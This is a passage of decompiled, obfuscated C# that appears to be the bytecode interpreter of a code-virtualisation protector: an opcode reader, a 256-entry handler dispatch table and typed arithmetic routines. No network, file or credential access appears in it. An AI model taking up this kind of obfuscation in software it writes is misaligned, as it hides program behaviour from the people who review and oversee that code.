				type = this._0008(_0008, obj, ref flag, _000E);
				if (flag)
				{
					global::_0005_200A.m__000E_200A.Add(_0008, type);
				}
			}
		}
		if (_000E)
		{
			this._0008((MemberInfo)type);
		}
		return type;
	}

	private static void _0002(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(-1);
	}

	private void _0008(int _0008)
	{
		global::_0005 obj = _000E();
		if (obj is global::_0003_2001)
		{
			this.m__0002_200A[_0008] = obj;
		}
		else
		{
			this.m__0002_200A[_0008]._0005_2008_2006_2000_0008(obj);
		}
	}

	private void _0006_2001()
	{
		this.m__0008_2001 = this.m__0003;
		int key = this.m__000E_2001._0002();
		this.m__0003 += 4u;
		global::_0005_200A.m__000F_2001.TryGetValue(key, out var value);
		value._000E(this, _0008(this.m__000E_2001, value._0008));
	}

	private static void _0003_2002(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(((_0002_2001_2000)_000E)._0008());
	}

	private global::_0005 _0008(_0003_2001_2000 _0008, byte _000E)
	{
		switch (_000E)
		{
		case 11:
			return null;
		case 0:
		{
			this.m__0003++;
			_000E_2003 obj2 = new _000E_2003();
			obj2._0008(_0008._0008());
			return obj2;
		}
		case 2:
		case 6:
			this.m__0003 += 4u;
			return new global::_000F(_0008._0002());
		case 10:
			this.m__0003 += 8u;
			return new _000E_2009(_0008._0008());
		case 3:
		case 7:
		{
			this.m__0003++;
			_0002_2001_2000 obj7 = new _0002_2001_2000();
			obj7._0008(_0008._0008());
			return obj7;
		}
		case 5:
		case 12:
		{
			this.m__0003 += 2u;
			_0008_2006 obj6 = new _0008_2006();
			obj6._0008(_0008._0008());
			return obj6;
		}
		case 4:
		{
			this.m__0003 += 4u;
			_000F_2007 obj5 = new _000F_2007();
			obj5._0008(_0008._0008());
			return obj5;
		}
		case 8:
		{
			this.m__0003 += 8u;
			_0005_2009 obj4 = new _0005_2009();
			obj4._0008(_0008._0008());
			return obj4;
		}
		case 1:
		{
			this.m__0003 += 4u;
			_000F_2008 obj3 = new _000F_2008();
			obj3._0008(_0008._0008());
			return obj3;
		}
		case 9:
		{
			int num = _0008._0002();
			global::_000F[] array = new global::_000F[num];
			for (int i = 0; i < num; i++)
			{
				array[i] = new global::_000F(_0008._0002());
			}
			this.m__0003 += (uint)((num + 1) * 4);
			global::_0005_2001 obj = new global::_0005_2001();
			obj._0008(array);
			return obj;
		}
		default:
			throw new Exception(_0006_001A._0008(588428553));
		}
	}

	private void _0005(int _0008)
	{
		_0003(new global::_000F(_0008));
	}

	private long _0008(string _0008)
	{
		MemoryStream memoryStream = new MemoryStream(global::_000E_2001_2000._0008(_0008));
		long result = new _0003_2001_2000(new _0005_2005(memoryStream, _000E()))._0008();
		memoryStream.Dispose();
		return result;
	}

	private static Dictionary<int, _0005_2001> _0008(_0002_200B _0008)
	{
		return new Dictionary<int, _0005_2001>(256)
		{
			{
				_0008._000F_2008_2000._0008(),
				new _0005_2001(_0008._000F_2008_2000, _000F_200A)
			},
			{
				_0008._000F_2001_2007._0008(),
				new _0005_2001(_0008._000F_2001_2007, _0003_2001_2007)
			},
			{
				_0008._0006_2001_2007._0008(),
				new _0005_2001(_0008._0006_2001_2007, _0008_2009_2000)
			},
			{
				_0008._0002_2009_2000._0008(),
				new _0005_2001(_0008._0002_2009_2000, _0003_2004_2000)
			},
			{
				_0008._0002_2001_2000._0008(),
				new _0005_2001(_0008._0002_2001_2000, _000E_200A_2007)
			},
			{
				_0008._0006_2003_2000._0008(),
				new _0005_2001(_0008._0006_2003_2000, _0006_2005_2000)
			},
			{
				_0008._0006_2007_2000._0008(),
				new _0005_2001(_0008._0006_2007_2000, _000F_2009_2000)
			},
			{
				_0008._0003_2004_2007._0008(),
				new _0005_2001(_0008._0003_2004_2007, _000E_2001)
			},
			{
				_0008._0008_200A._0008(),
				new _0005_2001(_0008._0008_200A, _000E_2002)
			},
			{
				_0008._0008_2006_2007._0008(),
				new _0005_2001(_0008._0008_2006_2007, _0006_2002_2000)
			},
			{
				_0008._000F_2008_2007._0008(),
				new _0005_2001(_0008._000F_2008_2007, _0005_2001_2007)
			},
			{
				_0008._0002_200B._0008(),
				new _0005_2001(_0008._0002_200B, _000F_2000)
			},
			{
				_0008._000F_200A_2000._0008(),
				new _0005_2001(_0008._000F_200A_2000, _000F_200B)
			},
			{
				_0008._000E_2009_2000._0008(),
				new _0005_2001(_0008._000E_2009_2000, _000E_2007_2000)
			},
			{
				_0008._0002_2006_2007._0008(),
				new _0005_2001(_0008._0002_2006_2007, _0005_2005_2000)
			},
			{
				_0008._0003_2000._0008(),
				new _0005_2001(_0008._0003_2000, _000F_2004_2000)
			},
			{
				_0008._000E_2002_2000._0008(),
				new _0005_2001(_0008._000E_2002_2000, _0002_2009_2000)
			},
			{
				_0008._0008_2005._0008(),
				new _0005_2001(_0008._0008_2005, _0006_2007_2000)
			},
			{
				_0008._000F_2004_2007._0008(),
				new _0005_2001(_0008._000F_2004_2007, _000F_2004)
			},
			{
				_0008._0006_2004_2007._0008(),
				new _0005_2001(_0008._0006_2004_2007, _000F_200B_2000)
			},
			{
				_0008._0002_200A._0008(),
				new _0005_2001(_0008._0002_200A, _0005_2006_2000)
			},
			{
				_0008._0003_2007_2000._0008(),
				new _0005_2001(_0008._0003_2007_2000, _0005_200A_2000)
			},
			{
				_0008._0002_2003._0008(),
				new _0005_2001(_0008._0002_2003, _0002_200B)
			},
			{
				_0008._0003_2008_2007._0008(),
				new _0005_2001(_0008._0003_2008_2007, _0008_2006_2000)
			},
			{
				_0008._000E_2004._0008(),
				new _0005_2001(_0008._000E_2004, _0002_2004_2000)
			},
			{
				_0008._000F_2000._0008(),
				new _0005_2001(_0008._000F_2000, _0006_2004_2007)
			},
			{
				_0008._0008_2007_2000._0008(),
				new _0005_2001(_0008._0008_2007_2000, _0003_2007)
			},
			{
				_0008._0008_2001_2007._0008(),
				new _0005_2001(_0008._0008_2001_2007, global::_0005_200A._0008)
			},
			{
				_0008._0008_200A_2007._0008(),
				new _0005_2001(_0008._0008_200A_2007, _000E_2004_2000)
			},
			{
				_0008._0003_200B_2000._0008(),
				new _0005_2001(_0008._0003_200B_2000, _0008_2007)
			},
			{
				_0008._0005_2006_2007._0008(),
				new _0005_2001(_0008._0005_2006_2007, _0005_200B)
			},
			{
				_0008._0002_2003_2000._0008(),
				new _0005_2001(_0008._0002_2003_2000, _000F_2002_2000)
			},
			{
				_0008._0005_2004_2007._0008(),
				new _0005_2001(_0008._0005_2004_2007, _0002_2008_2000)
			},
			{
				_0008._0003_2002._0008(),
				new _0005_2001(_0008._0003_2002, _000E_2005)
			},
			{
				_0008._000F_2003_2000._0008(),
				new _0005_2001(_0008._000F_2003_2000, _0003_2008)
			},
			{
				_0008._0003_2008_2000._0008(),
				new _0005_2001(_0008._0003_2008_2000, _0006_2003)
			},
			{
				_0008._0006_2005_2000._0008(),
				new _0005_2001(_0008._0006_2005_2000, _000F_2008_2000)
			},
			{
				_0008._0003_2006_2000._0008(),
				new _0005_2001(_0008._0003_2006_2000, _000E_2006)
			},
			{
				_0008._0008_2005_2000._0008(),
				new _0005_2001(_0008._0008_2005_2000, _0006_2002)
			},
			{
				_0008._0006_2006._0008(),
				new _0005_2001(_0008._0006_2006, _0003_2000)
			},
			{
				_0008._0006_2002._0008(),
				new _0005_2001(_0008._0006_2002, _0003_200A_2000)
			},
			{
				_0008._000F_2009_2000._0008(),
				new _0005_2001(_0008._000F_2009_2000, _0002_200A_2007)
			},
			{
				_0008._0006_2008_2007._0008(),
				new _0005_2001(_0008._0006_2008_2007, _000E_2003_2000)
			},
			{
				_0008._0005._0008(),
				new _0005_2001(_0008._0005, _0008_2002)
			},
			{
				_0008._000E_2003_2007._0008(),
				new _0005_2001(_0008._000E_2003_2007, _0006_2008_2000)
			},
			{
				_0008._0002_2006_2000._0008(),
				new _0005_2001(_0008._0002_2006_2000, _0008_2001)
			},
			{
				_0008._0005_2001_2000._0008(),
				new _0005_2001(_0008._0005_2001_2000, _0006_200A)
			},
			{
				_0008._0008_200A_2000._0008(),
				new _0005_2001(_0008._0008_200A_2000, _0002_2004)
			},
			{
				_0008._000E_2004_2000._0008(),
				new _0005_2001(_0008._000E_2004_2000, _0008_2001_2007)
			},
			{
				_0008._0006_200B._0008(),
				new _0005_2001(_0008._0006_200B, _0002_2006)
			},
			{
				_0008._0005_2004_2000._0008(),
				new _0005_2001(_0008._0005_2004_2000, _0002_2006_2000)
			},
			{
				_0008._0002_2001._0008(),
				new _0005_2001(_0008._0002_2001, _000F_2006_2000)
			},
			{
				_0008._000E_2002._0008(),
				new _0005_2001(_0008._000E_2002, _0008_2004_2007)
			},
			{
				_0008._0002_2007._0008(),
				new _0005_2001(_0008._0002_2007, _0006_2009)
			},
			{
				_0008._0005_2003_2007._0008(),
				new _0005_2001(_0008._0005_2003_2007, _0003_2000_2000)
			},
			{
				_0008._000E_2000._0008(),
				new _0005_2001(_0008._000E_2000, _0005_200B_2000)
			},
			{
				_0008._0006_2001._0008(),
				new _0005_2001(_0008._0006_2001, _0006_2006_2000)
			},
			{
				_0008._0002_200B_2000._0008(),
				new _0005_2001(_0008._0002_200B_2000, _0006_2006_2007)
			},
			{
				_0008._0005_200A._0008(),
				new _0005_2001(_0008._0005_200A, _0002_200A)
			},
			{
				_0008._0005_200A_2007._0008(),
				new _0005_2001(_0008._0005_200A_2007, _000E_2005_2000)
			},
			{
				_0008._0005_2002_2000._0008(),
				new _0005_2001(_0008._0005_2002_2000, _000E_2000)
			},
			{
				_0008._0003_2002_2000._0008(),
				new _0005_2001(_0008._0003_2002_2000, _0005_2001)
			},
			{
				_0008._000E_2005_2000._0008(),
				new _0005_2001(_0008._000E_2005_2000, _0003_2004)
			},
			{
				_0008._0006_2003_2007._0008(),
				new _0005_2001(_0008._0006_2003_2007, _000F_2005_2000)
			},
			{
				_0008._000F_2001_2000._0008(),
				new _0005_2001(_0008._000F_2001_2000, _0008_2007_2000)
			},
			{
				_0008._0006_200A._0008(),
				new _0005_2001(_0008._0006_200A, _0005_200A)
			},
			{
				_0008._0003_2003._0008(),
				new _0005_2001(_0008._0003_2003, _0005)
			},
			{
				_0008._0002_2008_2000._0008(),
				new _0005_2001(_0008._0002_2008_2000, _0005_2007)
			},
			{
				_0008._0006_2003._0008(),
				new _0005_2001(_0008._0006_2003, _000E_200A)
			},
			{
				_0008._0003._0008(),
				new _0005_2001(_0008._0003, _000F_2007)
			},
			{
				_0008._0006_2004_2000._0008(),
				new _0005_2001(_0008._0006_2004_2000, _0005_2002)
			},
			{
				_0008._0006_200B_2000._0008(),
				new _0005_2001(_0008._0006_200B_2000, _0008_200B)
			},
			{
				_0008._0002_2008._0008(),
				new _0005_2001(_0008._0002_2008, _0008_2000)
			},
			{
				_0008._0002_2000_2000._0008(),
				new _0005_2001(_0008._0002_2000_2000, _0006_2001_2007)
			},
			{
				_0008._0008_200B._0008(),
				new _0005_2001(_0008._0008_200B, _0002_200B_2000)
			},
			{
				_0008._000E_2001_2000._0008(),
				new _0005_2001(_0008._000E_2001_2000, _0008_2002_2000)
			},
			{
				_0008._000E_2008._0008(),
				new _0005_2001(_0008._000E_2008, _0006_2007)
			},
			{
				_0008._0003_200A._0008(),
				new _0005_2001(_0008._0003_200A, _000E_2007)
			},
			{
				_0008._0008_2009_2000._0008(),
				new _0005_2001(_0008._0008_2009_2000, _0003_2003_2000)
			},
			{
				_0008._000E_2008_2000._0008(),
				new _0005_2001(_0008._000E_2008_2000, _0002_2005_2000)
			},
			{
				_0008._0006_2004._0008(),
				new _0005_2001(_0008._0006_2004, _000E)
			},
			{
				_0008._000F_2003._0008(),
				new _0005_2001(_0008._000F_2003, _0006_200A_2007)
			},
			{
				_0008._000E_2006_2007._0008(),
				new _0005_2001(_0008._000E_2006_2007, _0006_200B_2000)
			},
			{
				_0008._0002_2001_2007._0008(),
				new _0005_2001(_0008._0002_2001_2007, _0005_2009_2000)
			},
			{
				_0008._0005_2000_2000._0008(),
				new _0005_2001(_0008._0005_2000_2000, _0005_2008)
			},
			{
				_0008._0008_2002_2000._0008(),
				new _0005_2001(_0008._0008_2002_2000, _0002_2001_2000)
			},
			{
				_0008._000E._0008(),
				new _0005_2001(_0008._000E, _0008_2003_2000)
			},
			{
				_0008._0008_2009._0008(),
				new _0005_2001(_0008._0008_2009, _0008_200A_2000)
			},
			{
				_0008._0003_2001._0008(),
				new _0005_2001(_0008._0003_2001, _0006_2000_2000)
			},
			{
				_0008._0002_2003_2007._0008(),
				new _0005_2001(_0008._0002_2003_2007, _0006_2008)
			},
			{
				_0008._0003_2005._0008(),
				new _0005_2001(_0008._0003_2005, _0003_2006)
			},
			{
				_0008._0003_2001_2007._0008(),
				new _0005_2001(_0008._0003_2001_2007, _0005_2006)
			},
			{
				_0008._0002_2005._0008(),
				new _0005_2001(_0008._0002_2005, _0005_2001_2000)
			},
			{
				_0008._000F_2007_2000._0008(),
				new _0005_2001(_0008._000F_2007_2000, _0005_2004_2007)
			},
			{
				_0008._0005_2003_2000._0008(),
				new _0005_2001(_0008._0005_2003_2000, _0005_2004_2000)
			},
			{
				_0008._000E_200A._0008(),
				new _0005_2001(_0008._000E_200A, _000F_2007_2000)
			},
			{
				_0008._000F_200B_2000._0008(),
				new _0005_2001(_0008._000F_200B_2000, _0002_2006_2007)
			},
			{
				_0008._0003_2004_2000._0008(),
				new _0005_2001(_0008._0003_2004_2000, _0003_2005)
			},
			{
				_0008._0003_2006._0008(),
				new _0005_2001(_0008._0003_2006, _0008_2004_2000)
			},
			{
				_0008._000F_2006_2007._0008(),
				new _0005_2001(_0008._000F_2006_2007, _000F_200A_2000)
			},
			{
				_0008._0005_2006_2000._0008(),
				new _0005_2001(_0008._0005_2006_2000, _0005_2004)
			},
			{
				_0008._0008_2006._0008(),
				new _0005_2001(_0008._0008_2006, _0008_2005_2000)
			},
			{
				_0008._0003_2004._0008(),
				new _0005_2001(_0008._0003_2004, _000F_2003)
			},
			{
				_0008._0008_2008_2007._0008(),
				new _0005_2001(_0008._0008_2008_2007, _0005_2002_2000)
			},
			{
				_0008._0008_2002._0008(),
				new _0005_2001(_0008._0008_2002, _000F_200A_2007)
			},
			{
				_0008._0002_2006._0008(),
				new _0005_2001(_0008._0002_2006, _000F_2009)
			},
			{
				_0008._000E_2001_2007._0008(),
				new _0005_2001(_0008._000E_2001_2007, _0006_2000)
			},
			{
				_0008._000E_2000_2000._0008(),
				new _0005_2001(_0008._000E_2000_2000, _0003_200B_2000)
			},
			{
				_0008._0005_2006._0008(),
				new _0005_2001(_0008._0005_2006, _000E_2002_2000)
			},
			{
				_0008._0008_2001_2000._0008(),
				new _0005_2001(_0008._0008_2001_2000, _0002_2002_2000)
			},
			{
				_0008._0006_2002_2000._0008(),
				new _0005_2001(_0008._0006_2002_2000, _0008_2008_2000)
			},
			{
				_0008._0006_2001_2000._0008(),
				new _0005_2001(_0008._0006_2001_2000, _0002_2001)
			},
			{
				_0008._0005_2008_2000._0008(),
				new _0005_2001(_0008._0005_2008_2000, _000E_2006_2007)
			},
			{
				_0008._0003_2008._0008(),
				new _0005_2001(_0008._0003_2008, _0003_200A)
			},
			{
				_0008._0002_2000._0008(),
				new _0005_2001(_0008._0002_2000, _000F_2004_2007)
			},
			{
				_0008._0005_2002._0008(),
				new _0005_2001(_0008._0005_2002, _000E_2001_2007)
			},
			{
				_0008._000F._0008(),
				new _0005_2001(_0008._000F, _0005_2000_2000)
			},
			{
				_0008._0002_200A_2000._0008(),
				new _0005_2001(_0008._0002_200A_2000, _0008_2009)
			},
			{
				_0008._000F_2000_2000._0008(),
				new _0005_2001(_0008._000F_2000_2000, _0002_2002)
			},
			{
				_0008._0005_200A_2000._0008(),
				new _0005_2001(_0008._0005_200A_2000, _0003_2004_2007)
			},
			{
				_0008._0005_2007_2000._0008(),
				new _0005_2001(_0008._0005_2007_2000, _000E_2008)
			},
			{
				_0008._0008_2008._0008(),
				new _0005_2001(_0008._0008_2008, _0006_2005)
			},
			{
				_0008._0008_2004_2000._0008(),
				new _0005_2001(_0008._0008_2004_2000, _000F_2005)
			},
			{
				_0008._0006_200A_2007._0008(),
				new _0005_2001(_0008._0006_200A_2007, _0003_2009)
			},
			{
				_0008._0002_200A_2007._0008(),
				new _0005_2001(_0008._0002_200A_2007, _0003_2007_2000)
			},
			{
				_0008._0003_2005_2000._0008(),
				new _0005_2001(_0008._0003_2005_2000, _000F)
			},
			{
				_0008._0005_200B_2000._0008(),
				new _0005_2001(_0008._0005_200B_2000, _0002_2000)
			},
			{
				_0008._0003_2000_2000._0008(),
				new _0005_2001(_0008._0003_2000_2000, _0003_2002_2000)
			},
			{
				_0008._000F_2008._0008(),
				new _0005_2001(_0008._000F_2008, _0006_2001_2000)
			},
			{
				_0008._0003_2007._0008(),
				new _0005_2001(_0008._0003_2007, _0002_2003_2000)
			},
			{
				_0008._0005_2001._0008(),
				new _0005_2001(_0008._0005_2001, _0003_2005_2000)
			},
			{
				_0008._000F_2005._0008(),
				new _0005_2001(_0008._000F_2005, _000F_2000_2000)
			},
			{
				_0008._0005_2005._0008(),
				new _0005_2001(_0008._0005_2005, _000E_200B)
			},
			{
				_0008._0002_2004._0008(),
				new _0005_2001(_0008._0002_2004, _0002_2000_2000)
			},
			{
				_0008._0005_2007._0008(),
				new _0005_2001(_0008._0005_2007, _0006)
			},
			{
				_0008._0008_2004_2007._0008(),
				new _0005_2001(_0008._0008_2004_2007, _0008_2006_2007)
			},
			{
				_0008._0008_2004._0008(),
				new _0005_2001(_0008._0008_2004, _0003_2006_2007)
			},
			{
				_0008._000E_2005._0008(),
				new _0005_2001(_0008._000E_2005, _0006_2009_2000)
			},
			{
				_0008._0002_2002_2000._0008(),
				new _0005_2001(_0008._0002_2002_2000, _0003_2001_2000)
			},
			{
				_0008._0002._0008(),
				new _0005_2001(_0008._0002, _0005_2003_2000)
			},
			{
				_0008._0008._0008(),
				new _0005_2001(_0008._0008, _000F_2001_2000)
			},
			{
				_0008._000F_2006_2000._0008(),
				new _0005_2001(_0008._000F_2006_2000, _0002_2005)
			},
			{
				_0008._000E_2003_2000._0008(),
				new _0005_2001(_0008._000E_2003_2000, _0002)
			},
			{
				_0008._000F_2002_2000._0008(),
				new _0005_2001(_0008._000F_2002_2000, _0008_2008_2007)
			},
			{
				_0008._0005_2008_2007._0008(),
				new _0005_2001(_0008._0005_2008_2007, _000E_2008_2007)
			},
			{
				_0008._000E_2007._0008(),
				new _0005_2001(_0008._000E_2007, _0003)
			},
			{
				_0008._000E_2003._0008(),
				new _0005_2001(_0008._000E_2003, _0005_2009)
			},
			{
				_0008._0006_2006_2007._0008(),
				new _0005_2001(_0008._0006_2006_2007, _000E_2009)
			},
			{
				_0008._000E_2004_2007._0008(),
				new _0005_2001(_0008._000E_2004_2007, _0005_2007_2000)
			},
			{
				_0008._0003_2009._0008(),
				new _0005_2001(_0008._0003_2009, _0003_2006_2000)
			},
			{
				_0008._000E_200A_2000._0008(),
				new _0005_2001(_0008._000E_200A_2000, _0006_2004_2000)
			},
			{
				_0008._000F_200A_2007._0008(),
				new _0005_2001(_0008._000F_200A_2007, _0008_2004)
			},
			{
				_0008._0005_2000._0008(),
				new _0005_2001(_0008._0005_2000, _0002_2009)
			},
			{
				_0008._0003_2009_2000._0008(),
				new _0005_2001(_0008._0003_2009_2000, _0002_2007_2000)
			},
			{
				_0008._000E_2001._0008(),
				new _0005_2001(_0008._000E_2001, _000F_2006_2007)
			},
			{
				_0008._000F_2002._0008(),
				new _0005_2001(_0008._0008_2008_2007, _0008_200A)
			},
			{
				_0008._0006_2009_2000._0008(),
				new _0005_2001(_0008._0006_2009_2000, _0005_2008_2000)
			},
			{
				_0008._000E_2006._0008(),
				new _0005_2001(_0008._000E_2006, _0008_2000_2000)
			},
			{
				_0008._0005_2009._0008(),
				new _0005_2001(_0008._0005_2009, _0002_2003)
			},
			{
				_0008._0008_2001._0008(),
				new _0005_2001(_0008._0008_2001, _0003_2009_2000)
			},
			{
				_0008._0008_200B_2000._0008(),
				new _0005_2001(_0008._0008_200B_2000, _0006_2006)
			},
			{
				_0008._0005_2005_2000._0008(),
				new _0005_2001(_0008._0005_2005_2000, _0005_2005)
			},
			{
				_0008._000F_2005_2000._0008(),
				new _0005_2001(_0008._000F_2005_2000, _000E_2003)
			},
			{
				_0008._000F_2007._0008(),
				new _0005_2001(_0008._000F_2007, _0005_2003)
			},
			{
				_0008._0003_200A_2000._0008(),
				new _0005_2001(_0008._0003_200A_2000, _000E_2004_2007)
			},
			{
				_0008._000F_2006._0008(),
				new _0005_2001(_0008._000F_2006, _0006_2004)
			},
			{
				_0008._000F_2004._0008(),
				new _0005_2001(_0008._000F_2004, _000E_200B_2000)
			},
			{
				_0008._0006_2000_2000._0008(),
				new _0005_2001(_0008._0006_2000_2000, _0006_2001)
			},
			{
				_0008._000F_2009._0008(),
				new _0005_2001(_0008._000F_2009, _000E_2008_2000)
			},
			{
				_0008._0003_2001_2000._0008(),
				new _0005_2001(_0008._0003_2001_2000, _000E_2000_2000)
			},
			{
				_0008._0005_2003._0008(),
				new _0005_2001(_0008._0005_2003, _0008_2006)
			},
			{
				_0008._0006_2008_2000._0008(),
				new _0005_2001(_0008._0006_2008_2000, _000F_2003_2000)
			},
			{
				_0008._000F_200B._0008(),
				new _0005_2001(_0008._000F_200B, _0002_2008)
			},
			{
				_0008._0006_2008._0008(),
				new _0005_2001(_0008._0006_2008, _0008_2001_2000)
			},
			{
				_0008._0003_2003_2007._0008(),
				new _0005_2001(_0008._0003_2003_2007, _000E_2006_2000)
			},
			{
				_0008._0002_2008_2007._0008(),
				new _0005_2001(_0008._0002_2008_2007, _0005_2006_2007)
			},
			{
				_0008._0005_200B._0008(),
				new _0005_2001(_0008._0005_200B, _0006_200B)
			},
			{
				_0008._0008_2003_2007._0008(),
				new _0005_2001(_0008._0008_2003_2007, _0003_200B)
			},
			{
				_0008._0008_2006_2000._0008(),
				new _0005_2001(_0008._0008_2006_2000, _000E_2009_2000)
			},
			{
				_0008._000F_2001._0008(),
				new _0005_2001(_0008._000F_2001, _0006_2003_2000)
			},
			{
				_0008._000F_200A._0008(),
				new _0005_2001(_0008._000F_200A, _0006_200A_2000)
			},
			{
				_0008._0002_2005_2000._0008(),
				new _0005_2001(_0008._0002_2005_2000, _0008_200B_2000)
			},
			{
				_0008._0003_2006_2007._0008(),
				new _0005_2001(_0008._0003_2006_2007, _000E_2004)
			},
			{
				_0008._000E_2008_2007._0008(),
				new _0005_2001(_0008._000E_2008_2007, _0002_2007)
			},
			{
				_0008._0008_2007._0008(),
				new _0005_2001(_0008._0008_2007, _0008_2005)
			},
			{
				_0008._0008_2000._0008(),
				new _0005_2001(_0008._0008_2000, _0008_200A_2007)
			},
			{
				_0008._000E_200B._0008(),
				new _0005_2001(_0008._000E_200B, _000E_2001_2000)
			},
			{
				_0008._0003_2003_2000._0008(),
				new _0005_2001(_0008._0003_2003_2000, _0008_2003)
			},
			{
				_0008._0005_2008._0008(),
				new _0005_2001(_0008._0005_2008, _0005_200A_2007)
			},
			{
				_0008._0006_200A_2000._0008(),
				new _0005_2001(_0008._0006_200A_2000, _0003_200A_2007)
			},
			{
				_0008._0006_2006_2000._0008(),
				new _0005_2001(_0008._0006_2006_2000, _000F_2008)
			},
			{
				_0008._0008_2008_2000._0008(),
				new _0005_2001(_0008._0008_2008_2000, _000F_2001)
			},
			{
				_0008._0005_2001_2007._0008(),
				new _0005_2001(_0008._0005_2001_2007, _000F_2001_2007)
			},
			{
				_0008._0008_2003._0008(),
				new _0005_2001(_0008._0008_2003, _0005_2000)
			},
			{
				_0008._0002_2004_2007._0008(),
				new _0005_2001(_0008._0002_2004_2007, _0008_2008)
			},
			{
				_0008._0002_2007_2000._0008(),
				new _0005_2001(_0008._0002_2007_2000, _0002_2004_2007)
			},
			{
				_0008._0006_2009._0008(),
				new _0005_2001(_0008._0006_2009, _0003_2003)
			},
			{
				_0008._000E_2009._0008(),
				new _0005_2001(_0008._000E_2009, _000E_200A_2000)
			},
			{
				_0008._0003_200B._0008(),
				new _0005_2001(_0008._0003_200B, _0002_200A_2000)
			},
			{
				_0008._000E_200A_2007._0008(),
				new _0005_2001(_0008._000E_200A_2007, _000F_2006)
			},
			{
				_0008._0006_2005._0008(),
				new _0005_2001(_0008._0006_2005, _0003_2008_2000)
			},
			{
				_0008._0005_2009_2000._0008(),
				new _0005_2001(_0008._0005_2009_2000, _0003_2002)
			},
			{
				_0008._0008_2000_2000._0008(),
				new _0005_2001(_0008._0008_2000_2000, _000F_2002)
			},
			{
				_0008._0008_2003_2000._0008(),
				new _0005_2001(_0008._0008_2003_2000, _0003_2001)
			},
			{
				_0008._0002_2004_2000._0008(),
				new _0005_2001(_0008._0002_2004_2000, _0002_2001_2007)
			}
		};
	}

	private static void _000F_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		uint num = ((_000F_2008)_000E)._0008();
		_0008._0008(null, num);
	}

	private static void _0002_2005(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (!global::_0005_200A._000E(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _000E_2006(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(_0008._000E(obj));
	}

	private void _000F(bool _0008)
	{
		global::_0005 obj = _000E();
		short num = obj._0008() switch
		{
			1 => (!_0008) ? ((short)((global::_000F)obj)._0008()) : checked((short)((global::_000F)obj)._0008()), 
			13 => (!_0008) ? ((short)((_000E_2009)obj)._0008()) : checked((short)((_000E_2009)obj)._0008()), 
			19 => (!_0008) ? ((short)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((short)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((short)((_0005_2009)obj)._0008()) : checked((short)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((!_0008) ? ((short)(long)((_0005_2003)obj)._0008()) : checked((short)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((short)(int)((_0005_2003)obj)._0008()) : checked((short)(int)((_0005_2003)obj)._0008())), 
			_ => throw new InvalidOperationException(), 
		};
		global::_000F obj2 = new global::_000F();
		obj2._0008(num);
		_0003(obj2);
	}

	private void _0005(bool _0008)
	{
		uint num = this.m__0003_2001;
		while (true)
		{
			try
			{
				while (!this.m__000E_2004)
				{
					if (this.m__0008_2008.HasValue)
					{
						this.m__0003 = this.m__0008_2008.Value;
						this._0008((long)this.m__0003);
						this.m__0008_2008 = null;
					}
					else if (this.m__0003 >= num)
					{
						break;
					}
					_0006_2001();
				}
				break;
			}
			catch (object obj)
			{
				this._0008(obj, 0u);
				if (!_0008)
				{
					_0005(_0008: true);
					break;
				}
			}
		}
	}

	private static global::_0005 _0003(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0003)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					int num3 = ((!_0006) ? (num - num2) : checked(num - num2));
					return new global::_000F(num3);
				}
				uint num4 = (uint)((global::_000F)_0008)._0008();
				uint num5 = (uint)((global::_000F)_000E)._0008();
				uint num6 = ((!_0006) ? (num4 - num5) : checked(num4 - num5));
				return new global::_000F((int)num6);
			}
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._0006(new _000E_2009(((global::_000F)_0008)._0008()), _000E, _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					return global::_0005_200A._0006(new _000E_2009(((global::_000F)_0008)._0008()), new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return global::_0005_200A._0003(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._0006(_0008, _000E, _0006, _0003);
			}
			if (_000E._0008() == 1)
			{
				return global::_0005_200A._0006(_0008, new _000E_2009(((global::_000F)_000E)._0008()), _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType2 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return global::_0005_200A._0006(_0008, new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return global::_0005_200A._0006(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 8 && _000E._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(((_0005_2009)_0008)._0008() - ((_0005_2009)_000E)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong))
			{
				return global::_0005_200A._0003(new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
			}
			return global::_0005_200A._0003(new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
		}
		throw new InvalidOperationException();
	}

	private static void _000E_2001(_0005_200A _0008, global::_0005 _000E)
	{
		global::_000F obj = (global::_000F)_000E;
		MethodBase methodBase = _0008._0008(obj._0008());
